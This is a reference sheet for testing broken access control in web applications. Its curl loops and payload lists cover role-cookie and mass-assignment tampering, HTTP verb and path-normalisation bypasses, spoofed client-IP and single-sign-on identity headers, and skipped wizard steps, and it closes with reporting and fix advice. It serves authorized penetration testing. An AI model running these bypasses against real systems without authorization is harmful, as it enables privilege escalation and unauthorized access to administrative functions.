---
title: Access control — Reference
brand: Access <span>control</span>
tagline: Broken access control reference · by what the server answers
sub: Signing in says who you are. This is about what you are then allowed to do
---
A practical reference for testing **access control**: who may open which page and press which
button. It is organised by what the server answers when it says no. Use only on systems you are
authorized to test. Horizontal problems (another user's records) have their own reference: IDOR.

# Workflow

```
1. List every route: the menu, robots.txt, the JavaScript, comments, the sitemap, a wordlist.
2. Ask for each one three times: signed out, as yourself, as a second user (and as an admin if
   you were given one). Compare status, size and content, not what the menu shows.
3. Whatever answers 401, 403 or a redirect: ask again, differently. Who refused, and what did
   it look at?
4. Whatever you cannot open: can a field, a cookie or a header of yours change who you are?
```

```
B='http://TARGET'; X=(-b 'session=COOKIE')
for r in /admin /admin/users /api/users /payroll /export; do
  printf '%-16s nobody %s   me %s\n' "$r" \
    "$(curl -s -o /dev/null -w '%{http_code}/%{size_download}' "$B$r")" \
    "$(curl -s -o /dev/null -w '%{http_code}/%{size_download}' "${X[@]}" "$B$r")"
done
```

# What the answer means

| Answer | It means | Next |
|---|---|---|
| **200** on a page that is not on your menu | Nothing checks it | Done. Is it the same without a session? |
| **302** to the login page with a body of thousands of bytes | The page came with the redirect | Read the body |
| **401** with `WWW-Authenticate` | The web server asks, not the application | Other verbs, the file instead of the folder |
| **403** with the plain page of a proxy or web server | Something in front refused, by path or by address | Another path, another header |
| **403** with the look of the site | The application refused: it knows who you are | Change who you are: cookie, field, header, another step |
| **404** for a route the JavaScript names | It exists and wants something else | Another verb, `Accept`, `X-Requested-With` |
| **405** | It exists, and the verb is another | `POST`, `PUT`, `PATCH`, `DELETE` |
| **200** with "not allowed" in it | The browser decides | Read the whole answer |

# Finding what is not on your menu

## Pages nobody links to {#unlinked}

```
curl -s "$B/robots.txt"; curl -s "$B/sitemap.xml"
curl -s "${X[@]}" "$B/" | grep -oE '(href|src|action)="[^"]+"' | sort -u
curl -s "$B/assets/app.js" | grep -oE "['\"]/[A-Za-z0-9_./-]+['\"]" | sort -u
ffuf -u "$B/FUZZ" -b 'session=COOKIE' -w raft-medium-words-lowercase.txt -mc all -fc 404
```

Single-page applications and role-based menus ship the whole list of routes to every browser.
Fuzz below a forbidden folder too: a 403 on `/admin` says nothing about `/admin/export`.

```
/admin /administrator /dashboard /manage /console /internal /backstage /staff /backoffice
/api/admin /api/users /api/v1/users /debug /actuator /swagger.json /openapi.json /backup /old
```

## It redirects, but the page is there {#it-redirects-but-the-page-is-there}

In PHP, `header('Location: /login')` without `exit` sends the redirect **and goes on to print
the page**. Browsers follow and never show it. `curl` does not follow unless told to.

```
curl -si "$B/payroll" | head -20
curl -s "$B/payroll" | grep -oiE '<form[^>]*>|<input[^>]*>'      # forms to send without a session
```

In Burp: *Proxy settings, Match and replace*, response header `302 Found` to `200 OK`, to browse
the panel as if it were open. The same happens with a JavaScript redirect: the HTML is under it.

# Changing who you are

## The role travels with you {#the-role-travels-with-you}

Anything the server gave you and then believes when you bring it back.

| You see | Send |
|---|---|
| `role=user`, `admin=0`, `isAdmin=false` in a cookie | `role=admin`, `admin=1`, `isAdmin=true` |
| `eyJ1Ijoi...` with no dots: base64 | Decode, change, encode |
| `eyJ...eyJ...sig` | A JWT: see that reference |
| 32 hex characters that never change | `md5` of the user or the role |
| `"admin": false` in a JSON answer | The same field in the next request you send |

```
for v in admin administrator manager root staff 1 true; do
  printf '%-14s %s\n' "$v" "$(curl -s -o /dev/null -w '%{http_code} %{size_download}' -b "session=COOKIE; role=$v" "$B/admin")"
done
```

Also try it in the query string (`?admin=true`, `?debug=1`, `?role=admin`).

## One field too many {#one-field-too-many}

Mass assignment: the server copies every field of the request onto the record.

```
1. Find the full record: GET /api/me, the profile page, the answer to a save.
2. Send the save again with one extra field from that record.
3. Read the record back. Did it stick?
```

```
curl -s "${X[@]}" -X PATCH "$B/api/me" -H 'Content-Type: application/json' -d '{"phone":"1","clearance":3}'
curl -s "${X[@]}" "$B/profile" -d 'action=update&phone=1&is_admin=true'
```

```
is_admin=true  admin=1  role=admin  roles[]=admin  role_id=1  group=staff  level=9  clearance=9
verified=true  email_verified=1  active=1  approved=1  balance=99999  plan=enterprise  owner_id=1
```

Registration forms are the best place: an admin from the first request. If nothing seems to
change, sign out and in again. A deny list ("everything except id and role") always misses one.

## The lock is only in the browser

Disabled buttons, read-only and hidden fields, `maxlength`, a script that says no.

```
document.querySelectorAll('[disabled],[readonly],[hidden]').forEach(e => { e.disabled = false; e.readOnly = false; e.hidden = false; })
```

A `disabled` field is not sent at all, so add it by hand in the proxy. What matters is what the
server does with the request, so send the request.

# Asking differently

## Another verb {#another-verb}

```
for m in GET POST PUT PATCH DELETE OPTIONS FOO; do
  printf '%-8s %s\n' $m "$(curl -s -o /dev/null -w '%{http_code} %{size_download}' "${X[@]}" -X $m "$B/admin/thing")"
done
curl -sI "${X[@]}" "$B/admin/thing"        # HEAD
```

| The rule | What gets past |
|---|---|
| The check is on the POST of the form | The same data by GET, in the query string |
| Apache `<Limit GET POST>` | `PUT`, `PATCH`, `OPTIONS`, any invented verb (not `HEAD`: it counts as GET) |
| Spring `antMatchers(HttpMethod.GET, ...)` | `POST`, `PUT`, `HEAD` |
| The proxy blocks `PUT` and `DELETE` | `POST` with `X-HTTP-Method-Override: DELETE`, or `_method=DELETE` |

## Where you come from {#where-you-come-from}

"Internal network only" is decided from an address, and behind a proxy the address is a header.

```
for h in X-Forwarded-For X-Real-IP Client-IP X-Client-IP True-Client-IP X-Originating-IP X-Remote-Addr Forwarded; do
  printf '%-10s %s\n' "$(curl -s -o /dev/null -w '%{http_code}' "${X[@]}" -H "$h: 127.0.0.1" "$B/admin")" "$h"
done
```

Values: `127.0.0.1`, `localhost`, `::1`, the server's own address, the network named in the
error or in a comment (`10.13.0.7`), a list (`10.13.0.7, 8.8.8.8`), and `Forwarded: for=127.0.0.1`.
Applications differ on which end of a list they read.

## The proxy sees one path, the application another {#the-proxy-sees-one-path-the-application-another}

A rule in a proxy judges the request line. If the application routes on something else, the two
disagree.

```
curl -s "${X[@]}" -H 'X-Original-URL: /admin/users' "$B/"
curl -s "${X[@]}" -H 'X-Rewrite-URL: /admin/users' "$B/"
```

A `Vary: X-Original-URL` response header gives it away. Parameters stay in the real URL:
`/?id=7` with `X-Original-URL: /admin/delete`. Other ways of writing the same place, depending
on what sits behind the proxy:

```
/admin/   /admin/.   //admin   /./admin   /%61dmin   /ADMIN   /admin;x   /admin..;/   /x/..;/admin
/admin%20   /admin%09   /admin.json   /admin/index.php   /admin%3fx.php
```

Send them with `curl --path-as-is`, or curl tidies the path before it leaves.

## A header only the proxy may set {#a-header-only-the-proxy-may-set}

Single sign-on in front of an application usually ends in a header: `X-Forwarded-User`,
`X-Remote-User`, `Remote-User`, `X-WEBAUTH-USER`. The application believes it. The proxy must
remove whatever the client sent under that name, and "that name" is where it goes wrong.

```
for h in X-Forwarded-User X-Remote-User Remote-User X-User X-Authenticated-User X-WEBAUTH-USER; do
  printf '%-10s %s\n' "$(curl -s -o /dev/null -w '%{http_code}' -H "$h: admin" "$B/office")" "$h"
done
curl -s -H 'X_Forwarded_User: admin' "$B/office"       # underscores
curl -s -H 'X-Forwarded_User: admin' "$B/office"       # one of each
```

CGI, WSGI and PHP's `$_SERVER` turn header names into variables: capitals, dashes into
underscores. `X-Forwarded-User` and `X_Forwarded_User` become the same `HTTP_X_FORWARDED_USER`,
and a proxy that strips only the first lets the second through. You also need a valid name:
look for a user list first.

# Checked only in part

## Only the first step {#checked-halfway}

A wizard checks the role on screen one and trusts that nobody reaches screen three any other way.

```
curl -s "${X[@]}" "$B/admin/role" -d 'username=me&role=admin'
curl -s "${X[@]}" "$B/admin/role/done" -d 'username=me&role=admin&confirmed=1'
```

The address and the fields of the last step are in the JavaScript, in the form of step two if
you can see it, or guessable: `confirm=1`, `confirmed=true`, `step=3`, `action=save`.

| They check | Send |
|---|---|
| `Referer` | `-H 'Referer: http://TARGET/admin/role/confirm'` |
| `X-Requested-With` | `-H 'X-Requested-With: XMLHttpRequest'` |
| The form, not the JSON | The same data as `application/json`, and the other way round |
| At sign-in, not after | A session opened before the role was taken away |

## Another door {#another-door}

```
for v in v0 v1 v2 v3 beta internal mobile old; do
  printf '%-10s %s\n' $v "$(curl -s -o /dev/null -w '%{http_code} %{size_download}' "${X[@]}" "$B/api/$v/users")"
done
```

The old version of an API usually missed the check that the new one got, and often returns more
fields. Also: `/users.json`, `?format=json`, `/export`, GraphQL, WebSockets, another host name
(`dev.`, `staging.`), another port with no proxy in front.

# Reporting it

- Give the permission matrix: for each route, what each role should get and what it got.
- Show the request that proves it, as the lower role, with the status and the first lines of
  the answer.
- The fix: deny by default, one check on the server for every route and every verb, made from
  the session and nothing the client sends. Proxies do not authorise, they route.
